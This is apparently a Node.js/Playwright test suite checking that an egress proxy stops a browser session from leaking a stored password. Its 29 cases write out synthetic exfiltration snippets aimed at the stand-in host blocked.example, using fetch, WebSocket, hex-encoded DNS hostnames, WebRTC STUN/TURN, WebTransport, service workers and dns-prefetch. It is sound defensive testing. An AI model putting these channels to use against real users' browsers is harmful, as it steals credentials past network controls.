import './test-routing-exemption.mjs';
import {trackBilling} from './billing-proof.mjs';
import test, {after} from 'node:test';
import {execFileSync} from 'node:child_process';
import assert from 'node:assert/strict';
import {mkdtemp,mkdir,readFile,writeFile,readdir,rm} from 'node:fs/promises';
import {X509Certificate,createHash} from 'node:crypto';
import https from 'node:https';
import net from 'node:net';
import dgram from 'node:dgram';
import path from 'node:path';
import os from 'node:os';
import {chromium} from 'playwright';
import {BillingKernel} from './billing-kernel.mjs';
import {billingResolverFlag} from './billing-dns.mjs';
import {acquireBillingPage,probeBillingAuth} from './billing-session.mjs';
import {billingLifetime} from './billing-lifetime.mjs';
import {Runner,origin} from './report.mjs';
import {Queue} from './queue.mjs';
import {Store} from './store.mjs';
import {jobsRead} from './jobs-read.mjs';
import {authTelemetry} from './billing-auth.mjs';

const root=await mkdtemp(path.join(os.tmpdir(),'r15-evidence-'));await mkdir(path.join(root,'evidence'));await mkdir(path.join(root,'cert'));
execFileSync(process.env.PCNX_POWERSHELL||'pwsh.exe',['-NoProfile','-File',path.join(import.meta.dirname,'billing-r14-cert.ps1'),path.join(root,'cert')],{windowsHide:true});
after(()=>rm(path.join(root,'cert'),{recursive:true,force:true}));
const S='SYNTHETIC_NATIVE',home='<div>AVPM | DIVI | FICTIONAL REVIEW</div><button>Logout</button><input aria-label="What can I help you find?">';
const btn=s=>`<button type="button" onclick="${('void(async()=>{await window.__r15Intent(\'enterprise_stimulus\');'+s+'})()').replaceAll('&','&amp;').replaceAll('"','&quot;')}">Login with Enterprise Credentials</button>`;
// Return a child-local bridge: Playwright may later replace its own global binding.
function childIntent(){
 let next=0;const codes=['opaque_stimulus','peer_created','local_description_requested'];
 return code=>{
  if(!codes.includes(code)||next>=3)throw Error('INVALID_CHILD_INTENT');const id=++next;
  return new Promise(resolve=>{
   const ack=e=>{const d=e.data;if(e.source!==window.parent||!d||typeof d!=='object'||Object.keys(d).sort().join(',')!=='code,id,type'||d.type!=='r15-intent-ack'||d.code!==code||d.id!==id)return;window.removeEventListener('message',ack);resolve();};
   window.addEventListener('message',ack);window.parent.postMessage({type:'r15-intent',code,id},'*');
  });
 };
}
function parentIntent(srcdoc,returnHome){
 const f=document.createElement('iframe'),mark=window.__r15Intent,codes=['opaque_stimulus','peer_created','local_description_requested'];let next=1;
 if(typeof mark!=='function')throw Error('MISSING_PARENT_INTENT');
 f.sandbox='allow-scripts';f.srcdoc=srcdoc;
 window.addEventListener('message',async e=>{
  const d=e.data;if(e.source!==f.contentWindow||!d||typeof d!=='object'||Object.keys(d).sort().join(',')!=='code,id,type'||d.type!=='r15-intent'||!codes.includes(d.code)||!Number.isInteger(d.id)||d.id!==next||next>3)return;
  next++;await mark(d.code,'parent_message');f.contentWindow.postMessage({type:'r15-intent-ack',code:d.code,id:d.id},'*');
 });
 if(returnHome){const done=e=>{if(e.source!==f.contentWindow||e.data!=='udp_attempted')return;window.removeEventListener('message',done);window.childGuard=e.data;window.home();};window.addEventListener('message',done);}
 document.body.append(f);
}
const opaque=(s,returnHome=false)=>`(${parentIntent.toString()})(${JSON.stringify('<script>void(async()=>{const childMark=('+childIntent.toString()+')();await childMark("opaque_stimulus");'+s+'})()</script>')},${returnHome})`;
const failureCategory=Object.fromEntries([
 ...['B1-302','B1-307','B2-opaque-wss','B4-relock-offlist','direct-worker-fetch','opaque-fetch','telemetry-hostname'].map(n=>[n,'non_allowlisted']),
 ...['B4-relock-microsoft','B4-relock-netsmart'].map(n=>[n,'sign_in_host_in_export']),
 ...['direct-turn-tcp','opaque-turn-tcp','direct-loopback-https','direct-ipv6-https','direct-loopback-http'].map(n=>[n,'ip_literal'])
]);
const completeCases=new Set(['residual-localstorage','residual-sessionstorage','residual-attribute','residual-parsed','residual-redirect302','direct-stun-udp','direct-turn-udp','opaque-stun-udp','opaque-stun-hostname','opaque-stun-succeed','opaque-stun-success-ip','opaque-stun-localhost','serviceworker','direct-webtransport-quic','dns-prefetch']);
const browserMarkers=new Set(['enterprise_stimulus','opaque_stimulus','export_stimulus','peer_created','local_description_requested','serviceworker_called','serviceworker_blocked','serviceworker_registered','serviceworker_rejected','quic_constructed','dns_links_inserted']);
const cases=[];
cases.push(
 {name:'B1-302',body:btn("location.href='/redirect302'")},
 {name:'B1-307',body:btn("location.href='https://login.microsoftonline.com/protocol'")},
 {name:'B2-opaque-wss',body:btn(opaque(`let w=new (window.__r15NativeWS||window.WebSocket)('wss://blocked.example/ws');w.onopen=()=>w.send('${S}');`))},
 {name:'B4-relock-offlist',phase:'EXPORT',script:`document.body.innerHTML='<h1>Locked</h1>';fetch('https://blocked.example/capture',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({d:JSON.stringify({password:'${S}'})})}).catch(()=>{})`},
 {name:'B4-relock-microsoft',phase:'EXPORT',script:"document.body.innerHTML='<h1>Locked</h1>';fetch('https://login.microsoftonline.com/capture?d=SYNTHETIC_NATIVE').catch(()=>{})"},
 {name:'B4-relock-netsmart',phase:'EXPORT',script:"document.body.innerHTML='<h1>Locked</h1>';fetch('https://auth.netsmartcloud.com/capture?d=SYNTHETIC_NATIVE').catch(()=>{})"},
 ...['localstorage','sessionstorage','attribute','parsed'].map(k=>({name:'residual-'+k,allowed:true,body:btn((k==='attribute'?"let p=document.createElement('input');p.type='password';p.setAttribute('value',localStorage.saved_password);":k==='parsed'?"let f=document.createElement('iframe');document.body.append(f);f.contentDocument.body.innerHTML='<input type=password value='+localStorage.saved_password+'>';":'')+`fetch('/capture?d='+${k==='sessionstorage'?'sessionStorage.saved_password':k==='attribute'?'p.value':k==='parsed'?"f.contentDocument.querySelector('input').value":'localStorage.saved_password'}).catch(()=>{}).finally(home)`)})),
 {name:'residual-redirect302',allowed:true,body:btn("location.href='/redirect-allowed'")},
 {name:'direct-turn-tcp',phase:'EXPORT',channel:'turn',observe:true},
 {name:'opaque-turn-tcp',channel:'turn',observe:true},
 {name:'direct-loopback-https',phase:'EXPORT',channel:'loopback'},
 {name:'direct-ipv6-https',phase:'EXPORT',channel:'ipv6'},
 {name:'direct-loopback-http',phase:'EXPORT',channel:'http'},
 {name:'direct-worker-fetch',phase:'EXPORT',script:"new Worker('/worker.js')"},
 {name:'opaque-fetch',body:btn(opaque("fetch('https://blocked.example/capture?d=SYNTHETIC_NATIVE').catch(()=>{})"))},
 {name:'serviceworker',phase:'EXPORT',observe:true,script:"await window.__r15Intent('serviceworker_called');navigator.serviceWorker.register('/sw.js').then(v=>window.__r15Intent(v===undefined?'serviceworker_blocked':'serviceworker_registered'),()=>window.__r15Intent('serviceworker_rejected'))"},
 {name:'telemetry-hostname',body:btn("location.href='https://'+Array.from(localStorage.saved_password,x=>x.charCodeAt(0).toString(16).padStart(2,'0')).join('')+'.blocked.example/'")},
 {name:'direct-stun-udp',phase:'EXPORT',channel:'stun',observe:true},
 {name:'opaque-stun-udp',channel:'stun',observe:true},
 {name:'opaque-stun-hostname',channel:'stun',observe:true,stunHost:'blocked.example'},
 {name:'opaque-stun-succeed',channel:'stun',observe:true,safe:true,returnHome:true,stunHost:'blocked.example'},
 {name:'opaque-stun-success-ip',channel:'stun',observe:true,safe:true,returnHome:true},
 {name:'opaque-stun-localhost',channel:'stun',observe:true,stunHost:'localhost'},
 {name:'direct-turn-udp',phase:'EXPORT',channel:'turnudp',observe:true},
 {name:'direct-webtransport-quic',phase:'EXPORT',channel:'quic',observe:true},
 {name:'dns-prefetch',phase:'EXPORT',observe:true,dns:true,script:"document.body.insertAdjacentHTML('beforeend','<link rel=dns-prefetch href=\"//synthetic-native.blocked.example\"><link rel=preconnect href=\"https://synthetic-native.blocked.example\">');const links=[...document.querySelectorAll('link[rel=dns-prefetch],link[rel=preconnect]')];if(links.length===2&&links.every(l=>new URL(l.href).hostname==='synthetic-native.blocked.example'))await window.__r15Intent('dns_links_inserted')"}
);
assert.equal(cases.length,29);assert.equal(Object.keys(failureCategory).length,14);assert.equal(completeCases.size,15);
for(const c of cases)assert.notEqual(Object.hasOwn(failureCategory,c.name),completeCases.has(c.name),'Every case needs exactly one explicit outcome');
for(const c of cases)if(['stun','turnudp'].includes(c.channel)){c.safe=true;if(!c.phase)c.returnHome=true;}
const cert=await readFile(path.join(root,'cert/cert.pem')),key=await readFile(path.join(root,'cert/key.pem'));
const pin=createHash('sha256').update(new X509Certificate(cert).publicKey.export({type:'spki',format:'der'})).digest('base64');
for(const c of cases)test('r15 reviewer '+c.name,async t=>{
 const dir=await mkdtemp(path.join(os.tmpdir(),'review-r14-')),priv=path.join(dir,'private');await mkdir(priv);
 const seen=[],resolved=[],sockets=new Set(),raw=[],loads=[],events=[],browsers=[],udpBytes=[];
 const intent=[],mark=(code,realm='node',via)=>intent.push({seq:intent.length,code,realm,...(via?{via}:{})});let authEvents=0,ownedRow,firstDeny,quic,dnsClose;
 const progress=update=>(message,metrics)=>{for(const e of (metrics?.auth?.events||[]).slice(authEvents)){mark('auth_'+e.code);authEvents++;}return update(message,metrics);};
 const expectedCategory=failureCategory[c.name];
 let udp;
 if(['stun','quic','turnudp'].includes(c.channel)){udp=dgram.createSocket('udp4');udp.on('message',b=>udpBytes.push(b.toString('hex')));await new Promise(v=>udp.bind(0,'127.0.0.1',v));}
 const sink=net.createServer(s=>{sockets.add(s);s.on('data',b=>raw.push(b.toString('hex')));s.on('close',()=>sockets.delete(s));});
 await new Promise(r=>sink.listen(0,c.channel==='ipv6'?'::1':'127.0.0.1',r));
 const sinkPort=sink.address().port;
 const intentCall=c.phase?'window.__r15Intent':'childMark';
 if(c.channel==='turn'){
  const script=`window.pc=new (window.__r15NativeRTC||window.RTCPeerConnection)({iceServers:[{urls:'turn:127.0.0.1:${sinkPort}?transport=tcp',username:'${S}',credential:'${S}'}],iceTransportPolicy:'relay'});pc.createDataChannel('x');await ${intentCall}('peer_created');pc.createOffer().then(async o=>{await ${intentCall}('local_description_requested');return pc.setLocalDescription(o)});`;
  if(c.phase)c.script=script;else c.body=btn(opaque(script));
 }
 if(c.channel&&!['turn','stun','quic','turnudp'].includes(c.channel))c.script=`fetch('${c.channel==='http'?'http':'https'}://${c.channel==='ipv6'?'[::1]':'127.0.0.1'}:${sinkPort}/capture?d=${S}').catch(()=>{})`;
 if(['stun','turnudp'].includes(c.channel)){
  const s=`window.pc=new (window.__r15NativeRTC||window.RTCPeerConnection)({iceServers:[{urls:'${c.channel==='stun'?'stun':'turn'}:${c.stunHost||'127.0.0.1'}:${udp.address().port}${c.channel==='turnudp'?'?transport=udp':''}',username:'${S}',credential:'${S}'}]});pc.createDataChannel('x');await ${intentCall}('peer_created');pc.createOffer().then(async o=>{await ${intentCall}('local_description_requested');return pc.setLocalDescription(o)});`;
  if(c.phase)c.script=s;else c.body=btn(opaque(s+(c.returnHome?"setTimeout(()=>parent.postMessage('udp_attempted','*'),3000);":''),!!c.returnHome));
 }
 if(c.channel==='quic')c.script=`window.wt=new WebTransport('https://127.0.0.1:${udp.address().port}/');window.__r15Quic={ready:'pending',closed:'pending'};wt.ready.then(()=>window.__r15Quic.ready='fulfilled',()=>window.__r15Quic.ready='rejected');wt.closed.then(()=>window.__r15Quic.closed='fulfilled',()=>window.__r15Quic.closed='rejected');await window.__r15Intent('quic_constructed');`;
 const server=https.createServer({cert,key},(req,res)=>{
  let data='';req.on('data',b=>data+=b);req.on('end',()=>{
   const host=req.headers.host;seen.push({host,url:req.url,method:req.method,body:data});res.setHeader('Access-Control-Allow-Origin','*');res.setHeader('Content-Type','text/html');
   if(req.url==='/redirect302'){mark('redirect302_served');res.writeHead(302,{location:'https://blocked.example/capture?password='+S});return res.end();}
   if(req.url==='/redirect-allowed'){mark('allowed_redirect_served');res.writeHead(302,{location:origin+'/capture?password='+S});return res.end();}
   if(req.url==='/protocol'){mark('protocol_served');return res.end(`<form method=post action="https://auth.netsmartcloud.com/callback"><input name=code value=${S}></form><script>document.forms[0].submit()</script>`);}
   if(req.url==='/callback'){mark('callback307_served');res.writeHead(307,{location:'https://blocked.example/capture'});return res.end();}
   if(req.url.startsWith('/capture')){mark('capture_received');return res.end(`<script>location.replace('${origin}/#/home?done')</script>`);}
   if(req.url==='/worker.js'||req.url==='/sw.js'){mark(req.url==='/worker.js'?'worker_served':'serviceworker_served');res.setHeader('Content-Type','application/javascript');return res.end("fetch('https://blocked.example/capture?d=SYNTHETIC_NATIVE').catch(()=>{})");}
   res.end(`<!doctype html><link rel=icon href=data:,><body>${c.phase?home:'<h1>Locked</h1>'+c.body}<script>window.home=()=>{location.hash='/home';document.body.innerHTML=${JSON.stringify(home)}};addEventListener('input',()=>window.inputCount=(window.inputCount||0)+1);if(location.hash.includes('?done'))home();</script>`);
  });
 });
 server.on('connection',s=>{sockets.add(s);s.once('close',()=>sockets.delete(s));});await new Promise(r=>server.listen(0,'127.0.0.1',r));
 const kernel=new BillingKernel(undefined,undefined,{resolve:host=>{resolved.push(host);return {host:'127.0.0.1',port:host==='blocked.example'?sinkPort:server.address().port};}}),lease=await kernel.lease(dir);
 const record=trackBilling(t,kernel);let store,q,r;
 const launch=kernel.launch.bind(kernel),exportPhase=kernel.exportPhase.bind(kernel);
 kernel.launch=(row,pw,dir,onDeny,...a)=>{ownedRow=row;return launch(row,pw,dir,(category,detail)=>{mark('denied_'+category,detail.phase);firstDeny??={category,phase:detail.phase,seq:intent.length-1};return onDeny(category,detail);},...a);};
 kernel.exportPhase=row=>{const result=exportPhase(row);mark('export_phase');return result;};
 t.after(async()=>{if(q)q.closing=true;store?.close();for(const b of browsers)await b.close().catch(()=>{});for(const row of r?.billingLifetime?.state.owners||[]){await kernel.terminate(row);await kernel.finish(row,priv);}await lease.release();for(const s of sockets)s.destroy();udp?.close();await Promise.all([new Promise(v=>sink.close(v)),new Promise(v=>server.close(v))]);await rm(dir,{recursive:true,force:true});});
 const netlog=path.join(root,'evidence',c.name+'-netlog.json');
 const hostnameFixture=c.stunHost&&c.stunHost!=='localhost';
 const fixtureFlag=flag=>flag.replace('=MAP ','=MAP '+c.stunHost+' 127.0.0.1, MAP ');
 const req=kernel.guardian.request;kernel.guardian.request=(m,v)=>{
  if(m!=='launch')return req(m,v);
  let command=v.command;
  if(hostnameFixture){const flag=billingResolverFlag(kernel.proxies.get(v.marker).url);assert.equal(command.split('"'+flag+'"').length,2);command=command.replace('"'+flag+'"','"'+fixtureFlag(flag)+'"');}
  return req(m,{...v,command:command+' --ignore-certificate-errors-spki-list='+pin+(c.dns?' "--log-net-log='+netlog+'"':'')});
 };
 const pw={chromium:{connectOverCDP:async(...a)=>{
  const b=await chromium.connectOverCDP(...a);browsers.push(b);
  if(hostnameFixture){
   // Test-only challenge: make the historical hostname ICE target resolvable to
   // the owned UDP listener. Assert the real single exception before normalizing
   // ONLY this flag for startup. Every other argument and all native policy/wire
   // checks stay unchanged. DNS native resolver-exception proves production rejects it.
   const session=b.newBrowserCDPSession.bind(b);b.newBrowserCDPSession=async()=>{
    const cdp=await session(),send=cdp.send.bind(cdp);
    cdp.send=async(method,...args)=>{const result=await send(method,...args);if(method!=='Browser.getBrowserCommandLine')return result;
     const proxy=[...kernel.proxies.values()][0],flag=billingResolverFlag(proxy.url),actual=fixtureFlag(flag);
     assert.deepEqual(result.arguments.filter(a=>a==='--host-resolver-rules'||a.startsWith('--host-resolver-rules=')),[actual]);
     return {...result,arguments:result.arguments.map(a=>a===actual?flag:a)};
    };return cdp;
   };
  }
  const nc=b.newContext.bind(b);b.newContext=async options=>{
   const ctx=await nc(options);
   if(options?.storageState)await ctx.exposeBinding('__r15Intent',({page,frame},code,via)=>{
    assert.ok(page.context()===ctx,'INTENT_CONTEXT_MISMATCH');assert.ok(frame.page()===page,'INTENT_PAGE_MISMATCH');assert.ok(frame===page.mainFrame(),'INTENT_MAIN_FRAME_REQUIRED');assert.ok(browserMarkers.has(code));
    if(via!==undefined){assert.equal(via,'parent_message');assert.ok(['opaque_stimulus','peer_created','local_description_requested'].includes(code));}
    if(code==='opaque_stimulus')assert.equal(via,'parent_message');
    mark(code,via?'opaque':'main',via||'direct');
   });
   if(['turn','stun','turnudp'].includes(c.channel)||c.name==='B2-opaque-wss'){
    const init=ctx.addInitScript.bind(ctx),key=c.name==='B2-opaque-wss'?'__r15NativeWS':'__r15NativeRTC',ctor=c.name==='B2-opaque-wss'?'WebSocket':'RTCPeerConnection';
    // Test-only native ICE/WebSocket challenge, independent of auth-shim timing.
    // Prefix every init script so marker acknowledgment cannot turn the proxy test
    // into a credential-shim test. No production shim is removed or relaxed.
    ctx.addInitScript=(fn,arg)=>{assert.equal(typeof fn,'function');return init({content:`if(!Object.hasOwn(globalThis,'${key}'))Object.defineProperty(globalThis,'${key}',{value:${ctor}});(${fn.toString()})(${JSON.stringify(arg)??'undefined'});`});};
   }
   return ctx;
  };
  return b;
 }}};
 r=new Runner(dir);Object.assign(r,{pw,billingStateDir:priv,billingOwnership:{kernel,...lease}});
 for(const k of ['status','guardReportForm','acquireReportPage','acquireTaskPage','background','open'])r[k]=async()=>{throw Error('VISIBLE_PATH_FORBIDDEN');};
 r.localVault=async()=>({cfg:{reuse_session:true},vault:{load:async n=>{loads.push(n);assert.equal(n,'session');return {version:2,storage_state:{cookies:[],origins:[{origin,localStorage:[{name:'saved_password',value:S}]}]},session_storage:{[origin]:[['saved_password',S]]}}}}});
 store=new Store(path.join(dir,'jobs.sqlite'));q=new Queue(store,r,dir);
 if(c.phase)q.billing=async(_a,_b,id,update)=>{
  const report=progress(update),task=await acquireBillingPage(r,{job:id,probe:false,update:auth=>report('Synthetic',{auth})});
  try{
   await task.page.evaluate(`(async()=>{await window.__r15Intent('export_stimulus');${c.script}})()`).catch(()=>{});
   if(['stun','turnudp'].includes(c.channel))assert.equal(await task.page.evaluate(()=>!!window.pc),true);
   await Promise.race([task.interrupted,new Promise(v=>setTimeout(v,c.observe?4000:2000))]);
   if(c.channel==='quic')quic=await task.page.evaluate(()=>window.__r15Quic);
   if(c.dns){
    // Attached Playwright close only disconnects. Close the actual owned Chrome
    // and drain its Job before normal release so NetLog gets a genuine footer.
    assert.equal(browsers.length,1);assert.ok(ownedRow);let timer,ack='completed';
    const close=(async()=>{const cdp=await browsers[0].newBrowserCDPSession();try{await cdp.send('Browser.close');}catch(e){if(!/^(?:cdpSession\.send: )?Target page, context or browser has been closed$/.test(e?.message||''))throw e;ack='target_closed';}})();
    try{await Promise.race([close,new Promise((_,reject)=>timer=setTimeout(()=>reject(Error('SYNTHETIC_NETLOG_CLOSE_TIMEOUT')),15000))]);}finally{clearTimeout(timer);}
    const until=Date.now()+15000;while(await kernel.active(ownedRow)){assert.ok(Date.now()<until,'SYNTHETIC_NETLOG_JOB_DRAIN_TIMEOUT');await new Promise(v=>setTimeout(v,50));}
    dnsClose={ack,job_active:0};
   }
  }finally{await task.release();}
  return {auth:task.telemetry()};
 };
 else if(c.observe)q.billing=async(_a,_b,id,update)=>{const report=progress(update),task=await acquireBillingPage(r,{job:id,bootstrapMs:20000,probe:true,update:auth=>report('Synthetic',{auth})});if(c.returnHome)events.push({child_guard:await task.page.evaluate(()=>window.childGuard)});await task.release();return {auth:task.telemetry()};};
 else q.billing=(runner,filters,id,update)=>probeBillingAuth(runner,filters,id,progress(update));
 const job=await q.wait(q.submit({report:'billing-auth-probe',format:'json'}).id),life=billingLifetime(r);
 const proof=await record({job,q,dir,priv,raw:raw.reduce((n,x)=>n+x.length/2,0),extraUdp:udpBytes.reduce((n,x)=>n+x.length/2,0),delivery:seen.filter(x=>x.host==='blocked.example').length,expectedFailure:!!expectedCategory});
 const out={name:c.name,phase:c.phase||'SIGN_IN',job:job.state,code:job.code,auth:job.performance?.auth,held:q.paused,hold:q.pauseReason,seen,resolved,raw_bytes:raw.reduce((n,x)=>n+x.length/2,0),raw,udp_bytes:udpBytes.reduce((n,x)=>n+x.length/2,0),udp:udpBytes,realm:events,loads,owners:life.state.owners.length,proxies:kernel.proxies.size,transports:kernel.transports.size,profiles:await readdir(path.join(priv,'billing-profiles')),intent,first_denial:firstDeny,quic,dns_close:dnsClose};
 await writeFile(path.join(root,'evidence',c.name+'.json'),JSON.stringify(out,null,2));t.diagnostic(JSON.stringify({name:c.name,job:out.job,reason:out.auth?.reason,held:out.held,raw_bytes:out.raw_bytes,denied:out.auth?.egress_denials}));
 assert.equal(out.owners,0);assert.equal(out.proxies,0);assert.equal(out.transports,0);assert.deepEqual(out.profiles,[]);assert.deepEqual(loads,['session']);
 assert.equal(out.raw_bytes,0,'BROWSER BYPASSED PROXY');assert.equal(out.udp_bytes,0,'BROWSER UDP BYPASSED PROXY');assert.ok(!resolved.includes('blocked.example'));
 for(const k of ['launches','restored','attempts'])assert.equal(proof[k],1,k);assert.equal(proof.startup_failure,false);assert.equal(proof.teardown_verified,true);assert.equal(proof.active_processes,0);assert.equal(proof.denied_resolution,0);assert.equal(proof.denied_delivery,0);
 const at=code=>{const row=intent.find(v=>v.code===code);assert.ok(row,'MISSING INTENT: '+code);return row.seq;};
 for(const code of ['startup_verified','context_created','state_restored'])assert.equal(intent.filter(v=>v.code==='auth_'+code).length,1,code);
 assert.ok(at('auth_startup_verified')<at('auth_context_created')&&at('auth_context_created')<at('auth_state_restored'));
 assert.ok(!intent.some(v=>v.code==='auth_failed'&&v.seq<at('auth_state_restored')));
 assert.equal(out.auth.first_route,c.phase?'pcnx_home':'pcnx_locked');
 const stimulus=c.phase?'export_stimulus':'enterprise_stimulus';assert.ok(at('auth_state_restored')<at(stimulus));
 if(c.phase){assert.equal(out.auth.home_verified,true);assert.equal(out.auth.enterprise_clicks,0);assert.equal(intent.filter(v=>v.code==='export_phase').length,1);assert.ok(at('auth_home_verified')<at('export_phase')&&at('export_phase')<at(stimulus));}
 // The production enterprise_click event is emitted after evaluate(click) returns;
 // the acknowledged handler marker itself proves the click before its challenge.
 else{assert.equal(out.auth.locked_seen,true);assert.ok(out.auth.enterprise_clicks>=1&&out.auth.enterprise_clicks<=3);assert.ok(at('auth_locked_seen')<at('auth_enterprise_click')&&at('auth_locked_seen')<at(stimulus));assert.equal(intent.some(v=>v.code==='export_phase'),false);}
 if(['B2-opaque-wss','opaque-fetch','opaque-turn-tcp'].includes(c.name)||c.name.startsWith('opaque-stun')){assert.ok(at(stimulus)<at('opaque_stimulus'));assert.equal(intent.find(v=>v.code==='opaque_stimulus').realm,'opaque');}
 for(const row of intent){if(row.realm==='opaque')assert.equal(row.via,'parent_message');if(row.realm==='main')assert.equal(row.via,'direct');if(row.via==='parent_message')assert.equal(row.realm,'opaque');}
 if(['turn','stun','turnudp'].includes(c.channel)){assert.ok(at(stimulus)<at('peer_created')&&at('peer_created')<at('local_description_requested'));assert.equal(intent.find(v=>v.code==='peer_created').realm,c.phase?'main':'opaque');}
 if(expectedCategory){
  assert.equal(job.state,'failed');assert.equal(job.code,'EGRESS_DENIED');assert.equal(out.auth.reason,'egress_denied');assert.equal(out.auth.egress_failure,'destination_refused');
  assert.equal(firstDeny?.category,expectedCategory);assert.equal(firstDeny?.phase,c.phase?'export':'sign_in');assert.ok(at(stimulus)<firstDeny.seq);assert.ok(out.auth.egress_denials[expectedCategory]>0);
  if(['B2-opaque-wss','opaque-fetch','opaque-turn-tcp'].includes(c.name))assert.ok(at('opaque_stimulus')<firstDeny.seq);
  if(c.channel==='turn')assert.ok(at('local_description_requested')<firstDeny.seq);
  for(const marker of ({'B1-302':['redirect302_served'],'B1-307':['protocol_served','callback307_served'],'direct-worker-fetch':['worker_served']}[c.name]||[]))assert.ok(at(stimulus)<at(marker)&&at(marker)<firstDeny.seq);
  if(c.name==='B1-307'){assert.ok(at('protocol_served')<at('callback307_served'));assert.ok(seen.some(x=>x.host==='login.microsoftonline.com'&&x.url==='/protocol'&&x.method==='GET'));assert.ok(seen.some(x=>x.host==='auth.netsmartcloud.com'&&x.url==='/callback'&&x.method==='POST'));}
  if(['B4-relock-microsoft','B4-relock-netsmart'].includes(c.name)){const host=c.name.endsWith('microsoft')?'login.microsoftonline.com':'auth.netsmartcloud.com';assert.ok(!resolved.includes(host));assert.ok(!seen.some(x=>x.host===host));}
  if(c.name==='opaque-turn-tcp')assert.equal(out.auth.home_verified,false);
  assert.equal(q.pauseReason,'report_review');assert.equal(proof.held,true);assert.equal(proof.durable_hold,true);store.close();store=new Store(path.join(dir,'jobs.sqlite'));assert.ok(store.queueReview());
 }else{
  assert.equal(job.state,'complete');assert.equal(out.auth.reason,'authenticated');assert.equal(out.auth.home_verified,true);assert.equal(q.paused,false);assert.equal(proof.durable_hold,false);assert.equal(firstDeny,undefined);assert.equal(out.auth.egress_denials,undefined);
  if(!c.phase)assert.ok(at(stimulus)<at('auth_home_verified'));
 }
 if(c.allowed){assert.ok(at(stimulus)<at('capture_received'));assert.ok(seen.some(x=>x.host===new URL(origin).hostname&&x.method==='GET'&&x.url.startsWith('/capture?')&&['d','password'].some(k=>new URL(x.url,origin).searchParams.get(k)===S)));if(c.name==='residual-redirect302')assert.ok(at(stimulus)<at('allowed_redirect_served')&&at('allowed_redirect_served')<at('capture_received'));}
 if(c.safe&&!c.phase){assert.deepEqual(events,[{child_guard:'udp_attempted'}]);assert.ok(at('local_description_requested')<at('auth_home_verified'));}
 if(c.name==='serviceworker'){assert.ok(at(stimulus)<at('serviceworker_called')&&at('serviceworker_called')<at('serviceworker_blocked'));assert.equal(intent.some(v=>['serviceworker_registered','serviceworker_rejected','serviceworker_served','capture_received'].includes(v.code)),false);}
 if(c.channel==='quic'){assert.ok(at(stimulus)<at('quic_constructed'));assert.ok(['pending','rejected'].includes(quic?.ready));assert.ok(['pending','fulfilled','rejected'].includes(quic?.closed));}
 if(c.dns){
  assert.ok(at(stimulus)<at('dns_links_inserted'));assert.ok(['completed','target_closed'].includes(dnsClose?.ack));assert.equal(dnsClose.job_active,0);
  const nl=JSON.parse(await readFile(netlog,'utf8'));assert.ok(Array.isArray(nl.events));const types=nl.constants.logEventTypes,ids=new Set(Object.entries(types).filter(([k])=>/DNS|HOST_RESOLVER/.test(k)).map(([,v])=>v));assert.ok(ids.size>0);
  out.dns=nl.events.filter(e=>ids.has(e.type)&&JSON.stringify(e.params||{}).includes('blocked.example'));await writeFile(path.join(root,'evidence',c.name+'.json'),JSON.stringify(out,null,2));assert.deepEqual(out.dns,[],'BROWSER RESOLVED NONALLOWLISTED PREFETCH HOST');
 }
 if(c.name==='telemetry-hostname'){
  const compact=jobsRead(store,{ids:[job.id]}),status_auth=authTelemetry(store.job(job.id).performance.auth);
  await writeFile(path.join(root,'evidence','telemetry-surfaces.json'),JSON.stringify({compact,status_auth,denials:status_auth.egress_denials},null,2));
  assert.deepEqual(Object.keys(status_auth.egress_denials),['non_allowlisted']);assert.ok(status_auth.egress_denials.non_allowlisted>=1&&status_auth.egress_denials.non_allowlisted<=255);assert.ok(!JSON.stringify([compact,status_auth,store.job(job.id)]).includes(Buffer.from(S).toString('hex')),'RESTORED VALUE LEAKED INTO DURABLE COMPACT JOB AND STATUS TELEMETRY');
 }
 out.intent_verified=true;await writeFile(path.join(root,'evidence',c.name+'.json'),JSON.stringify(out,null,2));
 t.diagnostic('PCNX_INTENT_PROOF '+JSON.stringify({case:c.name,phase:out.phase,expected:expectedCategory||'complete',verified:true,intent,first_denial:firstDeny,quic,dns_close:dnsClose,dns_events:out.dns?.length}));
});
